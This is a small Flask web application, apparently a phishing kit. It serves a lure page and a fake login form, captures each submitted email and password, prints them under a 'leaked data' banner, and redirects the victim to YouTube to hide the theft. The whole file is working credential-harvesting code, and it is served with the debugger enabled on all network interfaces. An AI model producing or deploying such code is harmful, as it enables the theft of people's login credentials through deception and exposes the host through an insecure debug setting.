from flask import Flask, render_template, request, redirect

app = Flask(__name__)


@app.route("/")
def roue():
    return render_template("roue.html")


@app.route("/connexion.html", methods=["GET", "POST"])
def connexion():

    if request.method == "POST":

        email = request.form.get("email")
        password = request.form.get("password")

        print("\n===== DONNÉES LEAKER =====")
        print("Email :", email)
        print("Mot de passe :", password)
        print("=================================\n")

        return redirect("https://www.youtube.com/")

    return render_template("connexion.html")


if __name__ == "__main__":
    app.run(
        host="0.0.0.0",
        port=5000,
        debug=True
    )